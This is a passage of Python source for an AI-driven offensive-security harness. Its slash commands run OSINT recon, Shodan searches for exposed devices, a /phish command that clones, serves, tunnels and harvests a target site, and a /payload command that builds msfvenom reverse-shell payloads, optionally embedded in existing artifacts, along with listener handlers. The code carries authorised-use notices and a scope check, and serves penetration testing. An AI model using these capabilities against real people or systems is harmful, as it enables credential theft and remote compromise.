        t.append(str(case) + "\n", style=p.dim)
        t.append("  ◈ NOTICE    ", style=f"bold {p.amber}")
        t.append(
            "authorised use only — your own footprint, a consented audit, "
            "or a declared engagement\n",
            style=p.dim,
        )
        self._chat_pane().write_block(t)

        self._run_turn(
            prompt,
            display=f"⚑ /osint {kind.name} {label}",
            osint_case=case,
            # The whole point of the run is this file. Declaring it means a
            # model that narrates "Writing the report." and stops is asked
            # again, and one that still will not write it is reported as
            # having failed rather than ending in silence.
            deliverable=Deliverable(path=case / "report.md", label="report.md"),
        )

    def _finalise_osint(self, case: Path) -> None:
        """Archive the run's report, show it as a tree, clear the case directory.

        Reports are the one artefact worth keeping, so they move to
        ``<state_dir>/reports/`` and everything else — the clones, the raw API
        responses, the avatars — is deleted. A run that produced no report
        (failed, or interrupted before the write) is left untouched so the
        operator can see what it managed to collect.

        The tree is the point of the command ending here rather than on a path:
        a run that took twenty minutes should hand back its *findings*, not a
        filename. It is printed after the archive line so the path is still
        there for anyone who wants the full report.
        """
        report, cleaned = osint_mod.finalise_case(self.cfg, case)
        if report is not None:
            self._sys_line(f"report archived: {report}", ok=True)
            self._show_osint_tree(report)
            if cleaned:
                self._sys_line("case directory cleared (evidence discarded)")
        else:
            self._sys_line(
                f"no report found — case directory kept for inspection: {case}",
                warn=True,
            )

    def _show_osint_tree(self, report: Path) -> None:
        """Render an archived report as a tree in the transcript."""
        p = self.palette
        node = osint_tree_mod.parse_report_file(report)
        if not node.children:
            self._sys_line(
                f"no sections parsed from {report.name} — open it directly",
                warn=True)
            return

        t = Text()
        t.append("  ⚑ RESULT    ", style=f"bold {p.accent}")
        t.append(osint_tree_mod.summary_line(node), style=p.primary)
        t.append("\n")
        self._chat_pane().write_block(t)
        self._chat_pane().write_block(
            osint_tree_mod.render_tree(node, p))

    def _cmd_osint_tree(self, args) -> None:
        """/osint-tree [kind|path] — re-show a finished recon as a tree.

        The tree is printed when a run finalises, but a transcript scrolls and
        `/clear` empties it. Reports are archived permanently under
        ``<state_dir>/reports/``, so this reads one back — the answer to "show
        me that recon again", in this session or a later one. A case directory
        that never finalised counts too; see ``osint_tree.find_report``.
        """
        which = " ".join(args).strip() or None
        report = osint_tree_mod.find_report(self.cfg, which)
        if report is None:
            where = osint_mod.reports_dir(self.cfg)
            if which:
                # Say "recon", not "report": `<state_dir>/reports/` is shared
                # with /bug-hunt and /crack, so `/osint-tree crack` on a box
                # with crack reports archived would otherwise read as "that
                # file does not exist" when the truth is "that is not a recon".
                self._sys_line(
                    f"no recon report matches {which!r} — /osint-tree reads "
                    f"/osint runs only; try it with no argument for the latest",
                    warn=True)
            else:
                self._sys_line(
                    f"no recon reports found — run /osint first "
                    f"(archive: {where})", warn=True)
            return

        self._sys_line(f"report: {report}")
        self._show_osint_tree(report)

    def _osint_menu(self) -> None:
        """The kind list, shown by a bare `/osint`."""
        p = self.palette
        t = Text()
        t.append("  OSINT\n\n", style=f"bold {p.accent}")
        for name in osint_mod.KIND_ORDER:
            kind = osint_mod.OSINT_KINDS[name]
            built = kind.built
            t.append(f"  {'◉' if built else '○'} {name:<10}",
                     style=f"bold {p.accent}" if built else p.dim)
            t.append(kind.blurb + "\n", style=p.primary if built else p.dim)
        t.append("\n  usage: ", style=p.dim)
        t.append("/osint <kind> <target>\n", style=p.primary)
        # Read from cfg rather than hard-coding ~/.zimzilla: state_dir is
        # configurable, and a menu that names the wrong directory is worse
        # than one that names none.
        t.append("  evidence lands in ", style=p.dim)
        t.append(f"{Path(self.cfg.state_dir) / 'osint'}/<kind>-<target>-<stamp>/\n",
                 style=p.primary)
        self._chat_pane().write_block(t)

    # ---- leadgen ----------------------------------------------------------
    def _cmd_leadgen(self, args) -> None:
        """/leadgen <niche> <location> — local leads, passive audit, drafts.

        A router like `/osint`: validate the pair, open a case directory, then
        hand the phase sequence to the main agent as one turn — same tools,
        same scope guard, same transcript, same Ctrl+C.

        The split between the two halves is the only parsing decision here.
        Niche and location are both free text, so `--in` is the explicit
        separator: `/leadgen emergency plumbers --in Austin, TX` gives a
        two-word niche, while `/leadgen plumbers Austin TX` takes the first
        word as the niche and the rest as the location. Guessing further than
        that would silently run the wrong search.
        """
        p = self.palette

        if not args:
            self._leadgen_usage()
            return

        niche, location, err = self._leadgen_split(args)
        if err:
            self._sys_line(f"usage: /leadgen <niche> <location>  ({err})",
                           warn=True)
            return

        ok, err = leadgen_mod.validate(niche, location)
        if not ok:
            self._sys_line(f"usage: /leadgen <niche> <location>  ({err})",
                           warn=True)
            return

        if self.busy:
            self._sys_line("harness is busy — Ctrl+C to interrupt", warn=True)
            return

        case = leadgen_mod.case_dir(self.cfg, niche, location)
        prompt = leadgen_mod.build_prompt(niche, location, case)

        t = Text()
        t.append("  ◈ CASE      ", style=f"bold {p.accent}")
        t.append(leadgen_mod.label(niche, location) + "\n", style=p.primary)
        t.append("  ◈ EVIDENCE  ", style=f"bold {p.accent}")
        t.append(str(case) + "\n", style=p.dim)
        # Which phases can actually run, before a single request is made: a
        # run with no Places key has no leads, and saying so here is kinder
        # than a report that opens with an empty discovery table.
        rows = leadgen_mod.plan()
        ready = [r["phase"] for r in rows if r["ready"]]
        skipped = [f"{r['phase']} {r['reason']}" for r in rows if not r["ready"]]
        t.append("  ◈ PHASES    ", style=f"bold {p.accent}")
        t.append(" · ".join(ready), style=p.primary)
        if skipped:
            t.append("\n              skipped: " + " · ".join(skipped),
                     style=p.dim)
        t.append("\n")
        t.append("  ◈ NOTICE    ", style=f"bold {p.amber}")
        t.append(
            "for businesses you have a legitimate reason to contact — "
            "drafts are written to disk, never sent\n",
            style=p.dim,
        )
        self._chat_pane().write_block(t)

        self._run_turn(
            prompt,
            display=f"⚑ /leadgen {leadgen_mod.label(niche, location)}",
            finalise=lambda: self._finalise_leadgen(case,
                                                    interrupted=self._cancelled),
            # The report is the run's product. Declaring it means a model that
            # narrates "Writing the report." and stops is asked again, and one
            # that still will not write it is reported as having failed rather
            # than ending in silence — the same contract /osint has.
            deliverable=Deliverable(path=case / "report.md", label="report.md"),
        )

    @staticmethod
    def _leadgen_split(args) -> tuple[str, str, str]:
        """Split the argument list into (niche, location, error)."""
        words = [str(a) for a in args]
        if "--in" in words:
            i = words.index("--in")
            if words.count("--in") > 1:
                return "", "", "use --in once"
            niche = " ".join(words[:i])
            location = " ".join(words[i + 1:])
        else:
            if len(words) < 2:
                return "", "", "give a niche and a location"
            niche, location = words[0], " ".join(words[1:])
        # A quoted location (`"Austin, TX"`) arrives as two tokens with the
        # quote characters still attached — the command line is split on
        # whitespace here, not by a shell.
        niche = " ".join(niche.replace('"', " ").split())
        location = " ".join(location.replace('"', " ").split())
        if not niche:
            return "", "", "no niche before --in"
        if not location:
            return "", "", "no location given"
        return niche, location, ""

    def _finalise_leadgen(self, case: Path, interrupted: bool = False) -> None:
        """Archive the report and the drafts, clear the working directory.

        The report says what was found; the drafts are what the operator
        actually sends. Both are kept, everything else — raw API responses,
        fetched HTML, the audit JSON the report already cites — is deleted. A
        run that produced no report is left exactly as it is, drafts and all,
        so the operator can see how far it got.

        An *interrupted* run is kept even when it got as far as writing the
        report. `/osint` archives in that case; this command does not, because
        the thing an interrupted lead run most needs is to be looked at — which
        leads were reached, which were refused, where it stopped — and a
        cleanup that deletes the audit trail the moment Ctrl+C lands is the
        wrong default for a run whose output is a judgement call.
        """
        if interrupted:
            self._sys_line(
                f"run interrupted — case directory kept for inspection: {case}",
                warn=True,
            )
            return

        report, cleaned = leadgen_mod.finalise_case(self.cfg, case)
        if report is not None:
            self._sys_line(f"report archived: {report}", ok=True)
            drafts = leadgen_mod.archived_drafts(self.cfg, case)
            if drafts.is_dir():
                n = len(list(drafts.glob("*.md")))
                self._sys_line(f"{n} draft(s) archived: {drafts}", ok=True)
            else:
                self._sys_line("no drafts written — every lead was clean, "
                               "skipped, or out of scope")
            if cleaned:
                self._sys_line("case directory cleared (raw audit data discarded)")
            else:
                self._sys_line(
                    f"case directory kept — cleanup could not finish: {case}",
                    warn=True,
                )
        else:
            self._sys_line(
                f"no report found — case directory kept for inspection: {case}",
                warn=True,
            )

    def _leadgen_usage(self) -> None:
        """The phase list and key status, shown by a bare `/leadgen`."""
        p = self.palette
        t = Text()
        t.append("  LEAD GEN\n\n", style=f"bold {p.accent}")
        for row in leadgen_mod.plan():
            ready = row["ready"]
            t.append(f"  {'◉' if ready else '○'} {row['phase']:<11}",
                     style=f"bold {p.accent}" if ready else p.dim)
            t.append(row["blurb"] + "\n", style=p.primary if ready else p.dim)
            if not ready:
                t.append(f"    {row['reason']}\n", style=p.dim)
        t.append("\n  usage: ", style=p.dim)
        t.append("/leadgen <niche> <location>\n", style=p.primary)
        t.append("         /leadgen emergency plumbers --in Austin, TX\n",
                 style=p.dim)
        t.append("\n  drafts are written to disk and never sent.\n",
                 style=p.dim)
        t.append("  cases land in ", style=p.dim)
        t.append(f"{Path(self.cfg.state_dir) / 'leadgen'}/"
                 "<niche>-<location>-<stamp>/\n", style=p.primary)
        self._chat_pane().write_block(t)

    # ---- Shodan -----------------------------------------------------------
    # A named search is a *read* of Shodan's index followed by one analysis
    # turn. Nothing here touches the hosts the index returns: the turn is
    # asked to rank and ask, not to act. See zimzilla/shodan.py.
    def _cmd_shodan_key(self, args) -> None:
        """/shodan-api-setup [key] — store the Shodan API key.

        Written to ~/.zimzilla/shodan/source, mode 600, in the same profile
        format every other credential uses. The key is never echoed back — the
        confirmation names the file and the last four characters.
        """
        p = self.palette
        if not args:
            creds = shodan_mod.load_credentials()
            t = Text()
            t.append("  SHODAN API KEY\n\n", style=f"bold {p.accent}")
            if creds is None:
                t.append("  no key set.\n\n", style=p.amber)
            else:
                _, origin = creds
                t.append("  source: ", style=p.dim)
                t.append(origin + "\n\n", style=p.primary)
            t.append("  set it with  ", style=p.dim)
            t.append("/shodan-api-setup <key>\n", style=f"bold {p.primary}")
            t.append("  get a key at  ", style=p.dim)
            t.append("https://account.shodan.io\n", style=p.primary)
            t.append(f"  stored in     {shodan_mod.PROFILE}\n", style=p.dim)
            t.append("  or export     ", style=p.dim)
            t.append(f"{shodan_mod.ENV_VAR}=<key>\n", style=p.primary)
            self._chat_pane().write_block(t)
            return

        key = args[0].strip().strip("'\"")
        if not shodan_mod.looks_like_key(key):
            self._sys_line(
                "that does not look like a Shodan API key — paste just the key, "
                "not the whole `export` line", warn=True)
            return

        path = shodan_mod.save_key(key)
        shodan_mod.remember_session_key(key)
        # The plan decides whether a search returns host rows or only counts,
        # and it is the first thing the operator needs to know about a new key.
        self._shodan_plan = None
        self._check_shodan_plan(key)
        self._sys_line(f"Shodan key saved (…{key[-4:]}) to {path}", ok=True)
        self._sys_line("try /shodan-cam-search, /shodan-db-search or /shodan-search")

    @session_work(exclusive=True, thread=True)
    def _check_shodan_plan(self, key: str) -> None:
        """Report the plan, and what it means for these commands."""
        plan, err = shodan_mod.fetch_plan(key)
        self.call_from_thread(self._show_shodan_plan, plan, err)

    def _show_shodan_plan(self, plan, err: str) -> None:
        p = self.palette
        if plan is None:
            self._sys_line(f"could not read the Shodan plan: {err}", warn=True)
            return
        self._shodan_plan = plan
        t = Text()
        t.append("  ◈ SHODAN    ", style=f"bold {p.accent}")
        t.append(f"plan: {plan.name}\n", style=f"bold {p.primary}")
        if plan.search:
            t.append("  ◈ RECORDS   ", style=f"bold {p.accent}")
            t.append("host records available — searches return rows and facets\n",
                     style=p.dim)
        else:
            t.append("  ◈ RECORDS   ", style=f"bold {p.amber}")
            t.append("counts and facets only\n", style=p.dim)
            t.append("  ◈ NOTE      ", style=f"bold {p.amber}")
            t.append("Shodan gates /shodan/host/search at membership, for every "
                     "query — no filter makes it work on a free key. These "
                     "commands still answer: total, countries, products, ports, "
                     "orgs and versions.\n", style=p.dim)
        self._chat_pane().write_block(t)

    def _cmd_shodan_search(self, which: str, args) -> None:
        """/shodan-*-search — run a named search, then analyse the result.

        Parsing is shared by every facet: ``--limit N`` is stripped wherever it
        appears; for the fixed device facets a leading two-letter token is read
        as a country and anything after it is appended to the query verbatim.
        The two query-taking facets (``vuln``, ``raw``) use every remaining
        word as the query instead.
        """
        facet = shodan_mod.facet_for(which)
        if facet is None:                       # dispatch is static; belt and braces
            self._sys_line(f"unknown shodan search: {which}", warn=True)
            return

        # Flags first, so `--limit` cannot be mistaken for a country or a term.
        rest: list[str] = []
        limit = shodan_mod.DEFAULT_LIMIT
        i = 0
        while i < len(args):
            a = args[i]
            if a in ("--limit", "-n") and i + 1 < len(args):
                try:
                    limit = int(args[i + 1])
                except ValueError:
                    self._sys_line(f"--limit needs a number, not {args[i + 1]!r}",
                                   warn=True)
                    return
                i += 2
                continue
            if a.startswith("--limit="):
                try:
                    limit = int(a.split("=", 1)[1])
                except ValueError:
                    self._sys_line(f"--limit needs a number, not {a!r}", warn=True)
                    return
                i += 1
                continue
            rest.append(a)
            i += 1

        if limit < 1:
            self._sys_line("--limit must be at least 1", warn=True)
            return
        if limit > shodan_mod.MAX_LIMIT:
            self._sys_line(f"capping --limit at {shodan_mod.MAX_LIMIT}", warn=True)
            limit = shodan_mod.MAX_LIMIT

        creds = shodan_mod.load_credentials()
        if creds is None:
            self._sys_line(
                "no Shodan key — set one with /shodan-api-setup <key>", warn=True)
            return

        country = ""
        if facet is shodan_mod.RAW_FACET:
            query = " ".join(rest).strip()
        else:
            if rest and len(rest[0]) == 2 and rest[0].isalpha():
                country = rest[0].upper()
                rest = rest[1:]
            query = facet.build_query(country=country, extra=" ".join(rest))
        if not query:
            self._sys_line(
                f"usage: /{facet.command} {facet.target_label}", warn=True)
            return

        if self.busy:
            self._sys_line("harness is busy — Ctrl+C to interrupt", warn=True)
            return

        key, origin = creds
        self._sys_line(f"Shodan: {facet.label} · {query}  ({origin})")
        self._fetch_shodan(key, facet, query, limit, country)

    @session_work(exclusive=True, thread=True)
    def _fetch_shodan(self, key: str, facet, query: str, limit: int,
                      country: str) -> None:
        """The blocking calls, off the UI thread, then a call back on it.

        The plan is fetched once per session and cached: it changes only when
        the operator buys a plan, and a second HTTP call on every search is a
        wasted query credit.
        """
        started = time.time()
        plan = getattr(self, "_shodan_plan", None)
        if plan is None:
            plan, _ = shodan_mod.fetch_plan(key)
        result, err = shodan_mod.describe(key, facet, query, plan=plan, limit=limit)
        self.call_from_thread(
            self._show_shodan, facet, query, country, result, err, started, plan)

    def _show_shodan(self, facet, query: str, country: str, result,
                     err: str, started: float, plan=None) -> None:
        """Render the result block, then start the analysis turn.

        A failed count gets the error and no turn. An empty population gets the
        block and a hint, but no turn either: asking a model to analyse nothing
        invites it to invent a population. A busy harness gets the block and no
        turn — the results are still worth reading, and interleaving a second
        turn is never safe.
        """
        p = self.palette
        if result is None:
            self._sys_line(f"Shodan: {err}", warn=True)
            return
        if plan is not None:
            self._shodan_plan = plan

        took = time.time() - started
        t = Text()
        t.append("  ◈ SHODAN    ", style=f"bold {p.accent}")
        t.append(f"{facet.label}", style=f"bold {p.primary}")
        if country:
            t.append(f" · country:{country}", style=p.primary)
        t.append("\n")
        t.append("  ◈ QUERY     ", style=f"bold {p.accent}")
        t.append(query + "\n", style=p.dim)
        t.append("  ◈ TOTAL     ", style=f"bold {p.accent}")
        t.append(f"{result.total:,} hosts · {took:.1f}s\n", style=p.primary)

        # The facets are the answer on a free plan and the shape on a paid one,
        # so they are always rendered — before the host rows, which may be
        # absent.
        for name in shodan_mod.FACET_FIELDS:
            values = result.top(name)
            if not values:
                continue
            t.append(f"  ◈ {name.upper():<9} ", style=f"bold {p.accent}")
            for i, v in enumerate(values):
                if i:
                    t.append(" · ", style=p.dim)
                t.append(v.value, style=p.primary)
                t.append(f" ({v.count:,})", style=p.dim)
            t.append("\n")

        if result.hosts:
            t.append(f"\n  ◈ HOSTS     ", style=f"bold {p.accent}")
            t.append(f"{len(result.hosts)} records\n", style=p.dim)
            for h in result.hosts:
                t.append("  ")
                t.append(f"{h.ip}:{h.port:<5}", style=f"bold {p.primary}")
                if h.org:
                    t.append(f"  {h.org}", style=p.dim)
                ident = h.identity
                if ident:
                    t.append(f"  [{ident}]", style=p.amber)
                place = ", ".join(x for x in (h.city, h.country) if x)
                if place:
                    t.append(f"  {place}", style=p.dim)
                if h.vulns:
                    t.append("  ⚠ " + ",".join(h.vulns[:4]), style=f"bold {p.red}")
                t.append("\n")
        elif result.search_error:
            # Say *why* there are no rows. "403 — Requires membership" is the
            # answer to "why is this different from what I see on the site".
            t.append("\n  ◈ ROWS      ", style=f"bold {p.amber}")
            t.append(f"none — {result.search_error}\n", style=p.dim)
        else:
            t.append("\n  ◈ ROWS      ", style=f"bold {p.amber}")
            t.append("none — this plan returns counts and facets only\n", style=p.dim)

        if result.total:
            t.append("\n  ◈ NEXT      ", style=f"bold {p.accent}")
            t.append("the working model analyses this and asks you to pick a task\n",
                     style=p.dim)
        else:
            t.append("\n  no matches — try a wider query or drop the country "
                     "filter\n", style=p.amber)
        self._chat_pane().write_block(t)

        if not result.total:
            return
        if self.busy:
            self._sys_line("results shown; harness is busy — no analysis turn",
                           warn=True)
            return

        self._run_turn(
            shodan_mod.build_prompt(facet, result, country),
            display=f"◈ /{facet.command}"
                    + (f" {country}" if country else "")
                    + ("" if facet is shodan_mod.RAW_FACET else f" · {query}"),
        )

    # ---- /phish -----------------------------------------------------------
    def _cmd_phish(self, args) -> None:
        """/phish <host> — clone, serve, tunnel, harvest.

        Subcommands: ``stop`` tears the campaign down, ``status`` reprints
        the live URLs. A second ``/phish <host>`` replaces the running one.
        """
        if not args:
            self._phish_usage()
            return
        verb = args[0].lower()
        if verb in {"stop", "off", "kill"}:
            self._phish_stop()
            return
        if verb in {"status", "info"}:
            self._phish_status()
            return

        target = " ".join(args).strip()
        ok, err = phish_mod.validate_target(target)
        if not ok:
            self._sys_line(f"usage: /phish <host>  ({err})", warn=True)
            return

        host = phish_mod.normalise_target(target)
        allowed, reason = self.agent.scope.allows(host)
        if not allowed:
            self._sys_line(f"⛔ BLOCKED — {host} — {reason}", warn=True)
            return

        if self.busy:
            self._sys_line("harness is busy — Ctrl+C to interrupt", warn=True)
            return

        pane = self._zim_pane()
        if pane is not None:
            pane.show_campaign(host)

        p = self.palette
        t = Text()
        t.append("  ◈ PHISH     ", style=f"bold {p.accent}")
        t.append(f"{host}\n", style=p.primary)
        t.append("  ◈ NOTICE    ", style=f"bold {p.amber}")
        t.append(
            "authorised use only — your own property, a consented audit, "
            "or a declared engagement\n",
            style=p.dim,
        )
        self._chat_pane().write_block(t)
        self._launch_phish(target)

    # ---- /image-gen --------------------------------------------------------
    def _cmd_image_gen(self, args) -> None:
        """/image-gen [--model M] [--size WxH] [--dest PATH] <prompt>.

        Deterministic, not a model turn: the prompt goes straight to the image
        API and the bytes land on disk. The model gets the same capability as
        the ``generate_image`` tool — this is the operator's direct path to it.
        """
        from .. import imagegen as image_mod

        opts, err = image_mod.parse_args(list(args))
        if err:
            self._sys_line(err, warn=True)
            self._sys_line(image_mod.usage_lines()[0])
            return
        if opts.help:
            for line in image_mod.usage_lines():
                self._sys_line(line)
            return
        if opts.list_models:
            self._sys_line("image models: fetching the catalog…")
            self._fetch_image_models()
            return
        if not opts.prompt:
            for line in image_mod.usage_lines():
                self._sys_line(line)
            return
        if image_mod.credentials(self.cfg) is None:
            self._sys_line(
                "no image route — store an image key first", warn=True)
            return
        if self.busy:
            self._sys_line("harness is busy — Ctrl+C to interrupt", warn=True)
            return

        model = opts.model or image_mod.DEFAULT_MODEL
        size = opts.size or image_mod.DEFAULT_SIZE
        self._sys_line(f"image-gen: {opts.prompt}")
        self._sys_line(f"  model {model} · size {size} · this can take a minute")
        self._run_image_gen(opts)

    @session_work(exclusive=True, thread=True)
    def _run_image_gen(self, opts) -> None:
        """The blocking request, off the UI thread, then a call back on it."""
        from .. import imagegen as image_mod

        try:
            image = image_mod.generate(
                opts.prompt,
                model=opts.model,
                size=opts.size,
                dest=opts.dest,
                cfg=self.cfg,
                unsafe=self.cfg.unsafe,
            )
        except image_mod.ImageGenError as e:
            self.call_from_thread(self._sys_line, f"image-gen: {e}", True)
            return
        except Exception as e:  # noqa: BLE001 - a command must not take the app down
            self.call_from_thread(
                self._sys_line, f"image-gen: {type(e).__name__}: {e}", True)
            return
        self.call_from_thread(self._show_image_gen, image)

    def _show_image_gen(self, image) -> None:
        from ..sandbox import display_path

        rel = display_path(self.cfg.workdir, image.path)
        self._sys_line(f"image saved: {rel}", ok=True)
        self._sys_line(image.summary())
        if image.revised_prompt:
            self._sys_line(f"revised prompt: {image.revised_prompt}")
        self._sys_line(f"open it: xdg-open {rel}")

    @session_work(exclusive=True, thread=True)
    def _fetch_image_models(self) -> None:
        from .. import imagegen as image_mod

        models, err = image_mod.list_models()
        self.call_from_thread(self._show_image_models, models, err)

    def _show_image_models(self, models, err: str) -> None:
        p = self.palette
        if models is None:
            self._sys_line(f"could not fetch the image catalog: {err}", warn=True)
            return
        t = Text()
        t.append("  ◈ IMAGE MODELS\n\n", style=f"bold {p.accent}")
        if not models:
            t.append("  the catalog is empty — no image model is up right now\n",
                     style=p.dim)
        for m in models:
            t.append(f"  {m.id:<24}", style=f"bold {p.primary}")
            t.append(m.blurb + "\n", style=p.dim)
        self._chat_pane().write_block(t)

    # ---- /payload ----------------------------------------------------------
    def _cmd_payload(self, args) -> None:
        """/payload <ext> — analyse an extension, build a payload, print the listener.

        Deterministic, not a model turn: the extension is looked up in a table
        whose every pairing was measured against a real msfvenom, the argv is
        built from that row, and the build runs as a subprocess. Nothing here
        asks a model what an APK payload looks like, because the answer is a
        binary the operator is about to deliver and "the model recalled it"
        is not a good enough provenance for that.

        `--dry-run` prints the exact argv and builds nothing, which is the
        flag that makes this safe to point at a format you are unsure of. The
        argv it prints is the one the real run would use — same function, so
        the two cannot drift.
        """
        p = self.palette

        if not args:
            self._payload_list()
            return

        # `list` is a verb as well as the no-argument default, so
        # `/payload list` reads the way an operator expects.
        if args[0].lower() in ("list", "ls", "--list"):
            self._payload_list()
            return

        opts, err = _parse_payload_args(args)
        if err:
            self._sys_line(err, warn=True)
            return

        spec = payload_mod.resolve(opts["ext"])
        if spec is None:
            known = " ".join(payload_mod.extensions())
            self._sys_line(
                f"unknown extension: {opts['ext']} — /payload with no argument "
                f"lists them all", warn=True)
            self._sys_line(f"  {known}", warn=False)
            return

        lhost = opts["lhost"] or payload_mod.default_lhost()
        lport = opts["lport"]

        # The analysis is printed before anything is built, so a wrong
        # extension is caught by reading rather than by waiting for a build.
        self._chat_pane().write_block(
            self._render_payload_analysis(spec, lhost, lport, opts))

        if opts["handler_only"]:
            self._sys_line("--handler — nothing was built", ok=True)
            return

        if opts["dry_run"]:
            self._sys_line(
                "--dry-run — nothing was built, nothing was sent", ok=True)
            return

        if self.busy:
            self._sys_line("harness is busy — Ctrl+C to interrupt", warn=True)
            return

        case = payload_mod.case_dir(self.cfg, spec)
        out = Path(opts["out"]) if opts["out"] else case / payload_mod.output_name(
            spec, opts["payload"])

        # A template is resolved through the jail like every other path this
        # harness is handed: a bare `app.apk` has to mean `<workdir>/app.apk`,
        # not whatever the process cwd happens to be.
        template = None
        if opts["template"]:
            from ..sandbox import SandboxError, resolve_in_jail
            try:
                template = resolve_in_jail(
                    self.cfg.workdir, opts["template"], self.cfg.unsafe,
                    must_exist=True)
            except SandboxError as exc:
                self._sys_line(f"refused: {exc}", warn=True)
                return
            # APK templates are the one case msfvenom refuses on an old
            # apktool, and it refuses *after* unpacking — so it is checked
            # here, before the build, and the reason is named.
            if spec.ext == "apk":
                ok, why = payload_mod.apktool_supports_template()
                if not ok:
                    self._sys_line(
                        f"cannot use an APK template here: {why}", warn=True)
                    return

        self._sys_line(f"building {spec.ext} — this takes a few seconds…")
        self._build_payload(spec, lhost, lport, out, opts, template, case)

    @session_work(exclusive=True, thread=True)
    def _build_payload(self, spec, lhost, lport, out, opts, template,
                       case) -> None:
        """The blocking build, off the UI thread, then a call back on it.

        msfvenom takes seconds — an APK with a template takes longer — and a
        frozen TUI during a build reads as a hang. Same shape as every other
        blocking call in this file.
        """
        build = payload_mod.generate(
            spec, lhost=lhost, lport=lport, out=out,
            payload=opts["payload"], encoder=opts["encoder"],
            iterations=opts["iterations"], bad_chars=opts["bad_chars"],
            template=template,
        )
        self.call_from_thread(self._show_payload_build, build, case)

    def _show_payload_build(self, build, case: Path) -> None:
        """Report the build, write the handler, and say where both landed."""
        p = self.palette
        if not build.ok:
            self._sys_line(f"build failed: {build.error}", warn=True)
            # msfvenom's own output is the useful part when it fails, and it
            # is already captured — showing the tail costs nothing and saves
            # the operator re-running it by hand to see why.
            tail = (build.stderr or build.stdout or "").strip().splitlines()
            for line in tail[-6:]:
                self._sys_line(f"  {line}")
            return

        rc = case / "handler.rc"
        try:
            rc.write_text(
                payload_mod.handler_rc(build.spec, build.lhost, build.lport,
                                       build.payload),
                encoding="utf-8")
        except OSError:
            rc = None

        t = Text()
        t.append("  ◈ BUILT     ", style=f"bold {p.accent}")
        t.append(f"{build.out}\n", style=f"bold {p.primary}")
        t.append("  ◈ SIZE      ", style=f"bold {p.accent}")
        t.append(f"{payload_mod.human_size(build.size)}", style=p.primary)
        t.append(f"   in {build.seconds:.1f}s\n", style=p.dim)
        if build.sha256:
            t.append("  ◈ SHA256    ", style=f"bold {p.accent}")
            t.append(build.sha256[:32] + "…\n", style=p.dim)
        t.append("  ◈ PAYLOAD   ", style=f"bold {p.accent}")
        t.append(f"{build.payload}\n", style=p.primary)
        t.append("  ◈ CALLBACK  ", style=f"bold {p.accent}")
        t.append(f"{build.lhost}:{build.lport}\n", style=p.primary)
        if rc is not None:
            t.append("  ◈ HANDLER   ", style=f"bold {p.accent}")
            t.append(f"{rc}\n", style=p.dim)
        t.append("  ◈ CASE      ", style=f"bold {p.accent}")
        t.append(f"{case}\n", style=p.dim)
        t.append("\n  catch it with  ", style=p.dim)
        t.append(f"msfconsole -r {rc}" if rc else "msfconsole", style=p.primary)
        t.append("\n", style=p.dim)
        self._chat_pane().write_block(t)

    def _render_payload_analysis(self, spec, lhost, lport, opts) -> Text:
        """The analysis half: what this extension is, and what will be built.

        Printed before the build on purpose. An operator who typed the wrong
        extension sees it here, in the label and the "runs on" line, rather
        than after a build they did not want.
        """
        p = self.palette
        t = Text()
        t.append("  ◈ EXTENSION ", style=f"bold {p.accent}")
        t.append(f".{spec.ext}", style=f"bold {p.primary}")
        t.append(f"  {spec.label}\n", style=p.dim)
        t.append("  ◈ RUNS ON   ", style=f"bold {p.accent}")
        t.append(spec.runs_on + "\n", style=p.primary)
        t.append("  ◈ FORMAT    ", style=f"bold {p.accent}")
        if spec.format:
            t.append(f"-f {spec.format}\n", style=p.primary)
        else:
            t.append("(implied by the payload — `-f apk` is an error)\n",
                     style=p.amber)
        t.append("  ◈ PAYLOAD   ", style=f"bold {p.accent}")
        t.append(f"{opts['payload'] or spec.payload}\n", style=p.primary)
        t.append("  ◈ CALLBACK  ", style=f"bold {p.accent}")
        t.append(f"{lhost}:{lport}", style=p.primary)
        if not opts["lhost"]:
            t.append("  (this host's outbound address)", style=p.dim)
        t.append("\n")

        if spec.alternatives:
            t.append("  ◈ ALSO      ", style=f"bold {p.accent}")
            t.append(", ".join(spec.alternatives) + "\n", style=p.dim)

        if spec.notes:
            t.append("\n  NOTES\n", style=f"bold {p.accent}")
            for note in spec.notes:
                t.append("  · ", style=p.accent)
                t.append(note + "\n", style=p.dim)

        # The command, always — it is the thing an operator copies into their
        # own notes, and printing it is what makes --dry-run honest.
        out = Path(opts["out"]) if opts["out"] else Path(
            payload_mod.output_name(spec, opts["payload"]))
        argv = payload_mod.build_argv(
            spec, lhost=lhost, lport=lport, out=out, payload=opts["payload"],
            encoder=opts["encoder"], iterations=opts["iterations"],
            bad_chars=opts["bad_chars"],
            template=Path(opts["template"]) if opts["template"] else None,
        )
        t.append("\n  COMMAND\n", style=f"bold {p.accent}")
        t.append("  " + " ".join(payload_mod._quote(a) for a in argv) + "\n",
                 style=p.dim)

        if opts["handler_only"]:
            t.append("\n  HANDLER\n", style=f"bold {p.accent}")
            for line in payload_mod.handler_rc(
                    spec, lhost, lport, opts["payload"]).splitlines():
                t.append(f"  {line}\n", style=p.dim)
        return t

    def _payload_list(self) -> None:
        """Every extension this can build, grouped by target."""
        p = self.palette
        t = Text()
        t.append("  PAYLOAD\n\n", style=f"bold {p.accent}")
        t.append("  /payload <ext>", style=f"bold {p.primary}")
        t.append("   analyse the extension, build it, print the listener\n",
                 style=p.dim)
        t.append("  /payload <ext> --dry-run", style=f"bold {p.primary}")
        t.append("   print the command, build nothing\n", style=p.dim)
        t.append("  /payload <ext> --handler", style=f"bold {p.primary}")
        t.append("   the msfconsole listener only\n", style=p.dim)
        t.append("  /payload <ext> --template FILE", style=f"bold {p.primary}")
        t.append("   embed it in an existing artifact\n", style=p.dim)
        t.append("  /payload <ext> --lhost IP --lport N", style=f"bold {p.primary}")
        t.append("   set the callback\n", style=p.dim)

        groups: list[tuple[str, tuple[str, ...]]] = [
            ("ANDROID", ("apk",)),
            ("WINDOWS", ("exe", "dll", "msi", "ps1", "hta", "vbs", "vba", "bat")),
            ("LINUX / UNIX", ("elf", "so", "sh", "pl", "py", "rb", "js", "lua")),
            ("MACOS", ("macho", "dylib", "app")),
            ("JAVA", ("jar", "war", "jsp", "axis2")),
            ("WEB", ("aspx", "asp", "php")),
            ("SOURCE / SHELLCODE",
             ("c", "cs", "go", "nim", "rs", "zig", "asm", "bin", "b64", "hex",
              "txt")),
        ]
        for title, exts in groups:
            live = [e for e in exts if e in payload_mod.SPECS]
            if not live:
                continue
            t.append(f"\n  {title}\n", style=f"bold {p.accent}")
            for ext in live:
                spec = payload_mod.SPECS[ext]
